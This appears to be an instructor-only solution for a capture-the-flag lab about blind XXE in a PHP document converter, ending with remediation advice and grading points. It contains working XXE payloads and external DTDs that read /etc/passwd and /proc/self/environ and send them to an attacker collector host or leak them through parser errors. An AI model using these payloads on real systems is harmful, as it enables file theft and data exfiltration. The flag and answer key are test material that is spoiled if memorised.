# DocForge — Instructor Solution & Walkthrough

> Spoilers. For instructors / authors only. Keep out of the player bundle.

---

## Finding summary

| Field | Value |
|---|---|
| **Vulnerability** | XML External Entity (XXE) injection — blind, out-of-band + error-based |
| **CWE** | CWE-611: Improper Restriction of XML External Entity Reference |
| **Severity** | High–Critical (arbitrary file read, SSRF, OOB exfiltration) |
| **Affected component** | `POST /api/convert.php` — `DOMDocument::loadXML($xml, LIBXML_NOENT \| LIBXML_DTDLOAD)` |
| **Impact** | Read arbitrary files readable by `www-data`; SSRF/OOB callbacks; flag disclosure |
| **Root cause** | External entities + external DTD loading enabled on untrusted input; verbose parser errors returned to the client |

**Scenario:** the response is **blind** (metadata only, no reflection) but the app
returns parser **warnings**, which provides the error-based channel. The flag is a
**multi-line file at a non-standard path** given by the `FLAG_PATH` env var;
players discover it by reading `/proc/self/environ` (NUL-separated → needs
`php://filter` base64), then read the flag error-based.

---

## Setup
Run the collector (the OOB server) on a host the container can reach:
```bash
cd attacker && python3 collector.py --host host.docker.internal --port 9095
```
All payloads below are posted to `http://TARGET:8080/api/convert.php` as the raw
body (`Content-Type: application/xml`) or as a `document` file upload.

---

## Step 1 — Recon & confirm blind
Upload a benign SVG → the report shows `root`, `elements`, etc. Now try classic
reflection:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<r>&xxe;</r>
```
The response does **not** contain the file content — only metadata. **Blind.**
But notice the app returns a `warnings` array: that is the foothold for
error-based exfil. Prove external entities resolve at all with an OOB ping:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://host.docker.internal:9095/dtd/passwd"> %dtd; ]>
<r>x</r>
```
The collector logs a hit → external DTD loading confirmed.

## Step 2 — Exfiltrate /etc/passwd out-of-band
`/etc/passwd` is multi-line; a value with newlines can't go out in a URL. The fix
is `php://filter` base64 (one newline-free token). The `/dtd/passwd` DTD does
exactly this:
```
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/leak?d=%file;'>">
%eval;
%exfil;
```
Payload:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://host.docker.internal:9095/dtd/passwd"> %dtd; ]>
<r>x</r>
```
The collector prints the base64 callback and decodes `/etc/passwd`. (This is the
DNS/HTTP OOB channel — with interactsh the same request is captured in its log.)

## Step 3 — Discover FLAG_PATH via /proc/self/environ
The flag is at a non-standard path. `/proc/self/environ` holds it (`FLAG_PATH=`),
but that file is **NUL-separated** — libxml aborts on the NUL byte
(`invalid char value 0`) if you read it directly. Base64 it first with
`php://filter`, and exfil **error-based** (so you don't even need egress for this
step). `/dtd/environ`:
```
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/proc/self/environ">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
```
Payload → the response `warnings` contains:
```
... failed to load external entity "file:///nonexistent/SVNfU0FORE...base64..."
```
base64-decode the string after `nonexistent/` → the full environment, including:
```
FLAG_PATH=/var/www/.docforge/storage/9f3a1c/flag.txt
```

> **Instructor note — why the web server is `php -S` as `www-data`, not Apache.**
> `/proc/self/environ` is only readable by a process that is *dumpable*. When a
> process starts as root and `setuid()`s down to a service user (what Apache and
> php-fpm do), Linux clears the dumpable flag and `/proc/self/environ` becomes
> `root:root 0400` — the web user can no longer read its own environ, and this
> step silently fails (`xmlLoadEntityContent input error`). A process launched
> directly as `www-data` never drops privileges, stays dumpable, and can read it.
> This is a real-world nuance worth teaching: the `/proc/self/environ` XXE trick
> works against web processes that *didn't* drop from root, and quietly doesn't
> against ones that did. (`/etc/passwd` is world-readable, so Step 2 works either
> way — which is exactly how you'd diagnose it in the field.)

## Step 4 — Read the multi-line flag (error-based)
Now read that path. `/dtd/flag?path=/var/www/.docforge/storage/9f3a1c/flag.txt`:
```
<!ENTITY % file SYSTEM "file:///var/www/.docforge/storage/9f3a1c/flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
```
Payload → the response `warnings` leaks the **entire multi-line file** in the
error (libxml keeps the newlines):
```
Invalid URI: file:///nonexistent/DocForge Internal Vault — RESTRICTED
====================================
flag: CMC{bl1nd_00b_xx3_err0r_b4s3d_d0cf0rg3}
issued-to: cmc-training
rotate-before: 2027-01-01
```
If a target file contains characters that break the URI, swap line 1 for the
`php://filter` base64 form (as in Step 3) and decode.

## Flag
`CMC{bl1nd_00b_xx3_err0r_b4s3d_d0cf0rg3}` (or whatever you set via the build arg).

---

## Why each channel is needed (the teaching arc)
- **Reflection fails** → response is blind. → use a side channel.
- **OOB** works for exfil but a URL can't carry newlines → **base64 via
  `php://filter`** makes multi-line/binary files exfil-safe.
- **`/proc/self/environ`** has NUL bytes → raw XXE read aborts → base64 again.
- **Error-based** returns data in the parser message with no egress at all, and
  (via direct `file://`) preserves newlines, which is perfect for the multi-line
  flag.

## Root cause & remediation
**Root cause:** `DOMDocument::loadXML` is called with `LIBXML_NOENT |
LIBXML_DTDLOAD` on untrusted input, enabling external entity + external DTD
resolution; and raw parser errors are returned to the client.

**Fix:**
1. **Don't enable entity substitution / DTD loading for untrusted XML.** Drop
   `LIBXML_NOENT` and `LIBXML_DTDLOAD`. On modern libxml2 (≥ 2.9) external
   entities are off by default — keep them off.
2. **Reject DOCTYPE** outright for untrusted documents:
   ```php
   if (preg_match('/<!DOCTYPE/i', $xml)) { reject(); }
   ```
   or set `LIBXML_NONET` and a custom external entity loader that refuses
   everything.
3. **Disable network access** for the parser (`LIBXML_NONET`) so even a missed
   DTD can't SSRF/exfil.
4. **Never return raw parser errors** to clients — that is the error-based
   channel. Log them server-side; return a generic message.
5. Prefer a hardened parser / schema-validated, DTD-free formats (JSON) where
   possible.

## Grading / talking points
- Did they confirm blind (reflection fails) and pivot to a side channel?
- Can they explain why `php://filter` base64 is required for `/etc/passwd`
  (newlines) and `/proc/self/environ` (NUL)?
- Did they use `/proc/self/environ` to *discover* the path rather than guess it?
- Can they read the multi-line flag error-based and explain where the data
  surfaces (the `warnings` array)?
- Remediation: do they say "disable external entities + DTD, suppress errors",
  not "filter the payload"?
